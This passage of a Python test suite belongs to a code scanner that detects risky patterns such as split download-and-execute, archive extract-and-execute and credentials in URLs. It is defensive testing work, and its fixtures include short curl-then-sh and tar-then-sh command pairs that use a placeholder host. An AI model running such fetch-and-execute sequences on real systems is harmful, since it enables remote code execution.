        self.assertEqual(result["overall"]["recall"], 106 / 107)
        exceptions = {
            "code.credential_in_header_or_url_candidate": (26 / 38, 1.0),
            "code.split_download_and_execute_candidate": (17 / 18, 1.0),
            "code.archive_extract_and_execute_candidate": (1.0, 10 / 11),
        }
        for rule, metrics in result["per_rule"].items():
            with self.subTest(rule=rule):
                self.assertEqual((metrics["precision"], metrics["recall"]),
                                 exceptions.get(rule, (1.0, 1.0)))
        self.assertEqual(result["correlation"]["precision"], 1.0)
        self.assertEqual(result["correlation"]["recall"], 1.0)
        self.assertEqual(result["archive_correlation"]["precision"], 1.0)
        self.assertEqual(result["archive_correlation"]["recall"], 10 / 11)

    def test_corpus_v20_malformed_field_types_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        pair = self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation")
        manifest = {"schema": "bastionglass.corpus.v20", "version": "20", "entries": [good_entry]}
        invalid_manifests = {
            "wrong version": dict(manifest, version="19"),
            "unhashable schema": dict(manifest, schema=[]),
            "unhashable version": dict(manifest, version={}),
            "unhashable rules": dict(manifest, entries=[dict(good_entry, expected_rules=[{}])]),
            "unhashable category": dict(manifest, entries=[dict(good_entry, category=[])]),
            "unhashable pair category": dict(manifest, entries=[dict(pair, category={})]),
            "unhashable correlation": dict(manifest, entries=[dict(pair, correlation=[])]),
            "unhashable pair outcome": dict(manifest, entries=[dict(pair, expected_outcome={})]),
        }
        for label, malformed in invalid_manifests.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {}, raw_manifest=json.dumps(malformed).encode())
                with self.assertRaisesRegex(bg.BoundaryError, "^invalid_corpus$"):
                    bg.evaluate_corpus(path)

    def test_corpus_v20_rejects_symlinked_fixture_directories(self):
        entry = self.entry("ok", "nested/safe.py", "negative", [], "rules")
        path = Path(self.write_corpus([entry], {},
                                     schema="bastionglass.corpus.v20", version="20"))
        with tempfile.TemporaryDirectory() as outside_path:
            outside = Path(outside_path)
            (outside / "nested").mkdir()
            (outside / "nested" / "safe.py").write_text("print('synthetic')", encoding="utf-8")
            fixtures = path / "fixtures"
            fixtures.rmdir()
            fixtures.symlink_to(outside, target_is_directory=True)
            with self.assertRaisesRegex(bg.BoundaryError, "^invalid_corpus$"):
                bg.evaluate_corpus(str(path))
            fixtures.unlink()
            fixtures.mkdir()
            (fixtures / "nested").symlink_to(outside / "nested", target_is_directory=True)
            with self.assertRaisesRegex(bg.BoundaryError, "^invalid_corpus$"):
                bg.evaluate_corpus(str(path))
            (fixtures / "nested").unlink()
            (fixtures / "nested").mkdir()
            (fixtures / "nested" / "safe.py").write_text("print('synthetic')", encoding="utf-8")
            self.assertEqual(bg.evaluate_corpus(str(path))["mismatches"], [])

    def test_corpus_multifile_entry_measured(self):
        # One correlating pair and one non-correlating pair: the
        # correlation's precision/recall is measured the same way the
        # single-file rules are, on the labeled entries only.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation"),
             self.multifile_entry("inspect", ["c.sh", "d.sh"], "negative", "no_correlation")],
            {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n",
             "c.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "d.sh": "cat setup.sh\n"},
            schema="bastionglass.corpus.v12", version="12")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["entries_evaluated"], 2)
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertEqual(result["correlation"]["true_negatives"], 1)
        self.assertEqual(result["correlation"]["false_positives"], 0)
        self.assertEqual(result["correlation"]["false_negatives"], 0)
        self.assertEqual(result["correlation"]["precision"], 1.0)
        self.assertEqual(result["correlation"]["recall"], 1.0)
        # The rule stats are untouched by multi-file entries.
        self.assertEqual(result["overall"]["true_positives"], 0)
        self.assertIsNone(result["overall"]["precision"])
        self.assertIsNone(result["overall"]["recall"])

    def test_corpus_multifile_entry_malformed_rejected(self):
        good = self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation")
        files = {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
                 "b.sh": "sh setup.sh\n"}
        cases = {
            "duplicate file in list": {"schema": "bastionglass.corpus.v12", "version": "12", "entries": [
                self.multifile_entry("pair", ["a.sh", "a.sh"], "positive", "correlation")]},
            "single file in list": {"schema": "bastionglass.corpus.v12", "version": "12", "entries": [
                self.multifile_entry("pair", ["a.sh"], "positive", "correlation")]},
            "empty files list": {"schema": "bastionglass.corpus.v12", "version": "12", "entries": [
                self.multifile_entry("pair", [], "positive", "correlation")]},
            "traversal file": {"schema": "bastionglass.corpus.v12", "version": "12", "entries": [
                self.multifile_entry("pair", ["a.sh", "../b.sh"], "positive", "correlation")]},
            "files not a list": {"schema": "bastionglass.corpus.v12", "version": "12", "entries": [
                {"id": "pair", "files": "a.sh", "category": "positive", "expected_rules": [], "expected_outcome": "correlation", "note": "synthetic"}]},
            "non-empty expected_rules": {"schema": "bastionglass.corpus.v12", "version": "12", "entries": [
                {"id": "pair", "files": ["a.sh", "b.sh"], "category": "positive", "expected_rules": ["code.dynamic_execution_candidate"], "expected_outcome": "correlation", "note": "synthetic"}]},
            "rules outcome": {"schema": "bastionglass.corpus.v12", "version": "12", "entries": [
                self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "rules")]},
            "both file and files keys": {"schema": "bastionglass.corpus.v12", "version": "12", "entries": [
                {"id": "pair", "file": "a.sh", "files": ["a.sh", "b.sh"], "category": "positive", "expected_rules": [], "expected_outcome": "correlation", "note": "synthetic"}]},
            "multifile entry in v11 manifest": {"schema": "bastionglass.corpus.v11", "version": "11", "entries": [good]},
        }
        for label, manifest in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], files, raw_manifest=json.dumps(manifest).encode())
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_multifile_mismatch_recorded(self):
        # A positive that does not correlate is a false negative; a
        # negative that does correlate is a false positive. Both are
        # recorded as mismatches with string expected/actual values.
        path = self.write_corpus(
            [self.multifile_entry("fn", ["a.sh", "b.sh"], "positive", "correlation"),
             self.multifile_entry("fp", ["c.sh", "d.sh"], "negative", "no_correlation")],
            {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "b.sh": "cat setup.sh\n",
             "c.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "d.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v12", version="12")
        result = bg.evaluate_corpus(path)
        self.assertEqual(len(result["mismatches"]), 2)
        by_id = {m["id"]: m for m in result["mismatches"]}
        self.assertEqual(by_id["fn"]["expected"], "correlation")
        self.assertEqual(by_id["fn"]["actual"], "no_correlation")
        self.assertEqual(by_id["fp"]["expected"], "no_correlation")
        self.assertEqual(by_id["fp"]["actual"], "correlation")
        self.assertEqual(result["correlation"]["false_negatives"], 1)
        self.assertEqual(result["correlation"]["false_positives"], 1)
        self.assertEqual(result["correlation"]["recall"], 0.0)
        self.assertEqual(result["correlation"]["precision"], 0.0)
        self.assertNotIn("setup.sh", json.dumps(result))

    def test_corpus_multifile_oversize_fixture_rejected(self):
        # One byte over the per-file cap in a multi-file entry is a
        # recorded rejection, not a correlation — the same counting the
        # single-file path applies to rejected reads.
        files = {"over.sh": b"a" * (bg.MAX_FILE_BYTES + 1),
                 "run.sh": "sh setup.sh\n"}
        path = self.write_corpus(
            [self.multifile_entry("over", ["over.sh", "run.sh"], "positive", "correlation")],
            files, schema="bastionglass.corpus.v12", version="12")
        result = bg.evaluate_corpus(path)
        self.assertEqual(len(result["mismatches"]), 1)
        self.assertEqual(result["mismatches"][0]["id"], "over")
        self.assertEqual(result["mismatches"][0]["actual"], "rejected:file_limit")
        self.assertEqual(result["correlation"]["false_negatives"], 1)
        self.assertEqual(result["correlation"]["recall"], 0.0)
        self.assertIsNone(result["correlation"]["precision"])

    def test_corpus_archive_multifile_entry_measured(self):
        # One correlating archive pair and one non-correlating pair: the
        # G43 correlation's precision/recall is measured the same way
        # the G37 correlation's is, on the labeled entries only, under
        # its own key.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="archive_extract_execute"),
             self.multifile_entry("inspect", ["c.sh", "d.sh"], "negative", "no_correlation", correlation="archive_extract_execute")],
            {"a.sh": "tar -xzf tool.tar.gz\n",
             "b.sh": "sh tool/install.sh\n",
             "c.sh": "tar -xzf tool.tar.gz\n",
             "d.sh": "sha256sum tool/install.sh\n"},
            schema="bastionglass.corpus.v14", version="14")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["entries_evaluated"], 2)
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["archive_correlation"]["true_positives"], 1)
        self.assertEqual(result["archive_correlation"]["true_negatives"], 1)
        self.assertEqual(result["archive_correlation"]["false_positives"], 0)
        self.assertEqual(result["archive_correlation"]["false_negatives"], 0)
        self.assertEqual(result["archive_correlation"]["precision"], 1.0)
        self.assertEqual(result["archive_correlation"]["recall"], 1.0)
        # No G37 multi-file entry, so the correlation key is absent.
        self.assertNotIn("correlation", result)
        # The rule stats are untouched by multi-file entries.
        self.assertEqual(result["overall"]["true_positives"], 0)
        self.assertIsNone(result["overall"]["precision"])
        self.assertIsNone(result["overall"]["recall"])

    def test_corpus_archive_multifile_mismatch_recorded(self):
        # A positive that does not correlate is a false negative; a
        # negative that does correlate is a false positive — counted
        # under archive_correlation, not under correlation.
        path = self.write_corpus(
            [self.multifile_entry("fn", ["a.sh", "b.sh"], "positive", "correlation", correlation="archive_extract_execute"),
             self.multifile_entry("fp", ["c.sh", "d.sh"], "negative", "no_correlation", correlation="archive_extract_execute")],
            {"a.sh": "tar -xzf tool.tar.gz\n",
             "b.sh": "sha256sum tool/install.sh\n",
             "c.sh": "tar -xzf tool.tar.gz\n",
             "d.sh": "sh tool/install.sh\n"},
            schema="bastionglass.corpus.v14", version="14")
        result = bg.evaluate_corpus(path)
        self.assertEqual(len(result["mismatches"]), 2)
        by_id = {m["id"]: m for m in result["mismatches"]}
        self.assertEqual(by_id["fn"]["expected"], "correlation")
        self.assertEqual(by_id["fn"]["actual"], "no_correlation")
        self.assertEqual(by_id["fp"]["expected"], "no_correlation")
        self.assertEqual(by_id["fp"]["actual"], "correlation")
        self.assertEqual(result["archive_correlation"]["false_negatives"], 1)
        self.assertEqual(result["archive_correlation"]["false_positives"], 1)
        self.assertEqual(result["archive_correlation"]["recall"], 0.0)
        self.assertEqual(result["archive_correlation"]["precision"], 0.0)
        self.assertNotIn("correlation", result)
        self.assertNotIn("tool.tar.gz", json.dumps(result))

    def test_corpus_archive_multifile_entry_malformed_rejected(self):
        good = self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="archive_extract_execute")
        files = {"a.sh": "tar -xzf tool.tar.gz\n",
                 "b.sh": "sh tool/install.sh\n"}
        cases = {
            "unknown correlation value": {"schema": "bastionglass.corpus.v14", "version": "14", "entries": [
                self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="download")]},
            "correlation not a string": {"schema": "bastionglass.corpus.v14", "version": "14", "entries": [
                {"id": "pair", "files": ["a.sh", "b.sh"], "category": "positive", "expected_rules": [], "expected_outcome": "correlation", "note": "synthetic", "correlation": 7}]},
            "correlation key in v13 manifest": {"schema": "bastionglass.corpus.v13", "version": "13", "entries": [good]},
            "correlation key on a single-file entry": {"schema": "bastionglass.corpus.v14", "version": "14", "entries": [
                {"id": "ok", "file": "a.sh", "category": "negative", "expected_rules": [], "expected_outcome": "rules", "note": "synthetic", "correlation": "archive_extract_execute"}]},
        }
        for label, manifest in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], files, raw_manifest=json.dumps(manifest).encode())
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v8_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v8", version="8")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "8")
        self.assertEqual(result["mismatches"], [])

    def test_corpus_v8_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v8 schema with v7 version": json.dumps({"schema": "bastionglass.corpus.v8", "version": "7", "entries": [good_entry]}).encode(),
            "v8 schema with v9 version": json.dumps({"schema": "bastionglass.corpus.v8", "version": "9", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v8_readme_matches_version(self):
        # G28 audit finding: the v7 README was a stale copy of the v6
        # README (heading "v6", "67 entries", the corpus/v6 command)
        # while v7 has 77 entries and twelve rules — the frozen v7
        # README is left untouched, and this test pins the new
        # version's README so the copy error cannot repeat.
        readme = (Path(bg.__file__).parent / "corpus" / "v8" / "README.md").read_text(encoding="utf-8")
        self.assertTrue(readme.startswith("# Labeled evaluation corpus v8\n"))
        self.assertIn("87 entries", readme)
        self.assertIn("--evaluate-corpus corpus/v8", readme)
        self.assertIn("thirteen rules", readme)
        self.assertNotIn("67 entries", readme)
        self.assertNotIn("--evaluate-corpus corpus/v6", readme)

    def test_corpus_v7_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v7", version="7")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "7")
        self.assertEqual(result["mismatches"], [])

    def test_corpus_v7_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v7 schema with v6 version": json.dumps({"schema": "bastionglass.corpus.v7", "version": "6", "entries": [good_entry]}).encode(),
            "v7 schema with v8 version": json.dumps({"schema": "bastionglass.corpus.v7", "version": "8", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v6_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v6", version="6")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "6")
        self.assertEqual(result["mismatches"], [])

    def test_corpus_v6_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v6 schema with v5 version": json.dumps({"schema": "bastionglass.corpus.v6", "version": "5", "entries": [good_entry]}).encode(),
            "v6 schema with v7 version": json.dumps({"schema": "bastionglass.corpus.v6", "version": "7", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v5_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v5 schema with v4 version": json.dumps({"schema": "bastionglass.corpus.v5", "version": "4", "entries": [good_entry]}).encode(),
            "v5 schema with v6 version": json.dumps({"schema": "bastionglass.corpus.v5", "version": "6", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v4_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v4 schema with v3 version": json.dumps({"schema": "bastionglass.corpus.v4", "version": "3", "entries": [good_entry]}).encode(),
            "v4 schema with v5 version": json.dumps({"schema": "bastionglass.corpus.v4", "version": "5", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v3_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v3", version="3")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "3")
        self.assertEqual(result["mismatches"], [])

    def test_corpus_v3_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v3 schema with v2 version": json.dumps({"schema": "bastionglass.corpus.v3", "version": "2", "entries": [good_entry]}).encode(),
            "v3 schema with v4 version": json.dumps({"schema": "bastionglass.corpus.v3", "version": "4", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v2_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v1 schema with v2 version": json.dumps({"schema": "bastionglass.corpus.v1", "version": "2", "entries": [good_entry]}).encode(),
            "v2 schema with v1 version": json.dumps({"schema": "bastionglass.corpus.v2", "version": "1", "entries": [good_entry]}).encode(),
            "v2 schema with v3 version": json.dumps({"schema": "bastionglass.corpus.v2", "version": "3", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_false_positive_lowers_precision(self):
        path = self.write_corpus(
            [self.entry("fp", "lookalike.py", "negative", [], "rules")],
            {"lookalike.py": "eval('synthetic')\n"})
        result = bg.evaluate_corpus(path)
        self.assertEqual(len(result["mismatches"]), 1)
        self.assertEqual(result["mismatches"][0]["id"], "fp")
        metrics = result["per_rule"]["code.dynamic_execution_candidate"]
        self.assertEqual(metrics["false_positives"], 1)
        self.assertEqual(metrics["precision"], 0.0)
        self.assertIsNone(metrics["recall"])

    def test_corpus_false_negative_lowers_recall(self):
        path = self.write_corpus(
            [self.entry("fn", "clean.py", "positive", ["code.dynamic_execution_candidate"], "rules")],
            {"clean.py": "print('synthetic')\n"})
        result = bg.evaluate_corpus(path)
        self.assertEqual(len(result["mismatches"]), 1)
        metrics = result["per_rule"]["code.dynamic_execution_candidate"]
        self.assertEqual(metrics["false_negatives"], 1)
        self.assertEqual(metrics["recall"], 0.0)
        self.assertIsNone(metrics["precision"])

    def test_corpus_malformed_manifest_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "duplicate keys": b'{"schema":"bastionglass.corpus.v1","schema":"bastionglass.corpus.v1","version":"1","entries":[]}',
            "wrong schema": json.dumps({"schema": "other", "version": "1", "entries": [good_entry]}).encode(),
            "wrong version": json.dumps({"schema": "bastionglass.corpus.v1", "version": "2", "entries": [good_entry]}).encode(),
            "empty entries": json.dumps({"schema": "bastionglass.corpus.v1", "version": "1", "entries": []}).encode(),
            "unknown rule": json.dumps({"schema": "bastionglass.corpus.v1", "version": "1", "entries": [self.entry("x", "safe.py", "positive", ["no.such_rule"], "rules")]}).encode(),
            "bad category": json.dumps({"schema": "bastionglass.corpus.v1", "version": "1", "entries": [self.entry("x", "safe.py", "mystery", [], "rules")]}).encode(),
            "duplicate id": json.dumps({"schema": "bastionglass.corpus.v1", "version": "1", "entries": [good_entry, good_entry]}).encode(),
            "traversal file": json.dumps({"schema": "bastionglass.corpus.v1", "version": "1", "entries": [self.entry("x", "../outside.py", "negative", [], "rules")]}).encode(),
            "bad outcome": json.dumps({"schema": "bastionglass.corpus.v1", "version": "1", "entries": [self.entry("x", "safe.py", "negative", [], "rejected")]}).encode(),
            "note too long": json.dumps({"schema": "bastionglass.corpus.v1", "version": "1", "entries": [self.entry("x", "safe.py", "negative", [], "rules", note="n" * 513)]}).encode(),
            "not json": b"\xff",
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_malformed_fixture_rejection_recorded(self):
        files = {"bad.py": b"\xff"}
        path = self.write_corpus(
            [self.entry("bad", "bad.py", "malformed", [], "rules")], files)
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["mismatches"][0]["actual"], "rejected:unsupported_encoding")
        path = self.write_corpus(
            [self.entry("bad", "bad.py", "malformed", [], "rejected:unsupported_encoding")], files)
        self.assertEqual(bg.evaluate_corpus(path)["mismatches"], [])

    def test_corpus_resource_bounds(self):
        # Manifest over the 128 KiB cap is rejected before any entry is read.
        path = self.write_corpus([], {}, raw_manifest=b" " * (bg.MAX_CORPUS_MANIFEST_BYTES + 1))
        with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
            bg.evaluate_corpus(path)
        # More than 256 entries is rejected.
        entries = [self.entry(f"e{i}", "safe.py", "negative", [], "rules") for i in range(257)]
        path = self.write_corpus(entries, {"safe.py": "print('synthetic')\n"})
        with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
            bg.evaluate_corpus(path)
        # One byte over the per-file cap is a recorded rejection, not a scan.
        files = {"over.py": b"a" * (bg.MAX_FILE_BYTES + 1), "at.py": b"a" * bg.MAX_FILE_BYTES}
        path = self.write_corpus([
            self.entry("over", "over.py", "resource-bound", [], "rejected:file_limit"),
            self.entry("at", "at.py", "resource-bound", [], "rules")], files)
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["entries_evaluated"], 2)

    def test_corpus_symlink_fixture_rejected(self):
        target = self.corpus / "fixtures" / "real.py"
        target.write_text("print('synthetic')\n")
        (self.corpus / "fixtures" / "link.py").symlink_to(target)
        path = self.write_corpus(
            [self.entry("link", "link.py", "negative", [], "rules")], {})
        with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
            bg.evaluate_corpus(path)

    def test_corpus_hardlinked_fixture_rejected(self):
        # G15 parity: a fixture with more than one link is rejected, the
        # same as a scanned project file in read_source.
        target = self.corpus / "fixtures" / "real.py"
        target.write_text("print('synthetic')\n")
        os.link(target, self.corpus / "fixtures" / "hard.py")
        path = self.write_corpus(
            [self.entry("hard", "hard.py", "negative", [], "rules")], {})
        with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
            bg.evaluate_corpus(path)
        # The hard link also poisons the original name: both names share
        # the inode, so both reads are rejected, not just the new one.
        path = self.write_corpus(
            [self.entry("real", "real.py", "negative", [], "rules")], {})
        with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
            bg.evaluate_corpus(path)

    def test_corpus_changed_during_read_rejected(self):
        # G15 parity: a fixture whose identity changes between the before
        # and after fstat is rejected. Deterministic simulation: the second
        # fstat returns a stat with a different size, as a mid-read swap
        # would produce.
        fixture = self.corpus / "fixtures" / "safe.py"
        fixture.write_text("print('synthetic')\n")
        real_fstat = os.fstat
        calls = {"n": 0}
        def fstat_twice(fd):
            result = real_fstat(fd)
            calls["n"] += 1
            if calls["n"] == 2:
                return os.stat_result((result.st_mode, result.st_ino,
                    result.st_dev, result.st_nlink, result.st_uid,
                    result.st_gid, result.st_size + 1, result.st_atime,
                    result.st_mtime, result.st_ctime))
            return result
        with patch("os.fstat", side_effect=fstat_twice):
            with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                bg._read_bounded_plain(str(fixture), bg.MAX_FILE_BYTES + 1)
        self.assertEqual(calls["n"], 2)

    def test_corpus_plain_read_parity_regular_file(self):
        # Negative case: an ordinary single-link regular file still reads
        # byte-for-byte, including the manifest path used by the evaluator.
        fixture = self.corpus / "fixtures" / "safe.py"
        content = b"print('synthetic')\n"
        fixture.write_bytes(content)
        self.assertEqual(
            bg._read_bounded_plain(str(fixture), bg.MAX_FILE_BYTES + 1),
            content)
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"})
        self.assertEqual(bg.evaluate_corpus(path)["mismatches"], [])

    def test_corpus_nonregular_read_rejected(self):
        # Malformed case: a FIFO is not a regular file, so the corpus read
        # rejects it instead of blocking or measuring it.
        fifo = self.corpus / "fixtures" / "pipe.py"
        os.mkfifo(fifo)
        with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
            bg._read_bounded_plain(str(fifo), bg.MAX_FILE_BYTES + 1)
        # A directory is likewise not a regular file.
        with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
            bg._read_bounded_plain(str(self.corpus / "fixtures"),
                                   bg.MAX_FILE_BYTES + 1)

    def test_corpus_read_limit_enforced_direct(self):
        # Resource-bound case: one byte over the limit is rejected by the
        # read itself, and exactly at the limit reads cleanly.
        fixture = self.corpus / "fixtures" / "big.py"
        fixture.write_bytes(b"a" * (bg.MAX_FILE_BYTES + 1))
        with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
            bg._read_bounded_plain(str(fixture), bg.MAX_FILE_BYTES)
        fixture.write_bytes(b"a" * bg.MAX_FILE_BYTES)
        self.assertEqual(
            len(bg._read_bounded_plain(str(fixture), bg.MAX_FILE_BYTES)),
            bg.MAX_FILE_BYTES)

    def test_corpus_evaluation_never_echoes_fixture_content(self):
        path = self.write_corpus(
            [self.entry("m", "marker.py", "positive", ["code.dynamic_execution_candidate"], "rules")],
            {"marker.py": "eval('synthetic-marker-123')\n"})
        result = bg.evaluate_corpus(path)
        self.assertNotIn("synthetic-marker-123", json.dumps(result))

    def test_corpus_cli_exit_codes(self):
        import io
        from contextlib import redirect_stdout
        output = io.StringIO()
        with redirect_stdout(output):
            code = bg.main(["--evaluate-corpus", self.shipped_corpus()])
        self.assertEqual(code, 0)
        self.assertEqual(json.loads(output.getvalue())["entries_evaluated"], 20)
        path = self.write_corpus(
            [self.entry("fp", "lookalike.py", "negative", [], "rules")],
            {"lookalike.py": "eval('synthetic')\n"})
        output = io.StringIO()
        with redirect_stdout(output):
            code = bg.main(["--evaluate-corpus", path])
        self.assertEqual(code, 1)
        with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
            bg.evaluate_corpus(str(self.corpus / "no-such-corpus"))


class BenignRegression(unittest.TestCase):
    """Benign regression fixtures (G18; Phase 2 G34; Phase 3 G38; Phase 4 G44; Phase 5 G47; Phase 6 G50; Phase 7 G55; Phase 8 G58; Phase 9 G61; Phase 10 G64).

    Realistic scripts that must scan clean — a false-positive guard for the
    growing rule set. The set is scanned through the real scan() path, so a
    rule change that starts flagging ordinary tooling fails here first. A
    negative control in the same class proves the guard is sensitive.
    """

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(prefix="bastionglass-benign-test-")
        self.workspace = Path(self.tmp.name)
        self.project = self.workspace / "project"
        self.project.mkdir()
        self.benign_dir = Path(bg.__file__).parent / "fixtures" / "benign"
        # Check every entry except the README so an unsupported suffix or
        # broken link fails setup instead of dropping a fixture from the scan.
        self.names = sorted(p.name for p in self.benign_dir.iterdir()
                            if p.name != "README.md")
        for name in self.names:
            source = self.benign_dir / name
            self.assertIn(source.suffix, (".sh", ".py"), name)
            self.assertFalse(source.is_symlink(), name)
            self.assertTrue(source.is_file(), name)
            self.assertLessEqual(source.stat().st_size, bg.MAX_FILE_BYTES, name)
            shutil.copyfile(source, self.project / name)

    def tearDown(self):
        self.tmp.cleanup()

    def test_shipped_benign_fixtures_scan_clean(self):
        self.assertEqual(len(self.names), 64)
        report = bg.scan(str(self.workspace), "project", self.names)
        self.assertTrue(report["complete"])
        # Sixty-three of the sixty-four fixtures scan clean. b04 is the
        # documented G9 scope limit the G25 rule closes: downloading an
        # installer to a file and then running that same file is now a
        # split-download-and-execute candidate by design, so b04 fires
        # exactly that one rule — the fixture is kept (never quietly
        # deleted) and the new scope is documented in
        # fixtures/benign/README.md; corpus v7 (G26) re-measures its
        # corpus counterpart n11 the same way.
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual([item["file_index"] for item in report["files"]],
                         list(range(len(self.names))))
        for item in report["files"]:
            with self.subTest(file_index=item["file_index"]):
                self.assertEqual(item["status"], "observed")
                name = self.names[item["file_index"]]
                if name == "b04-download-then-run.sh":
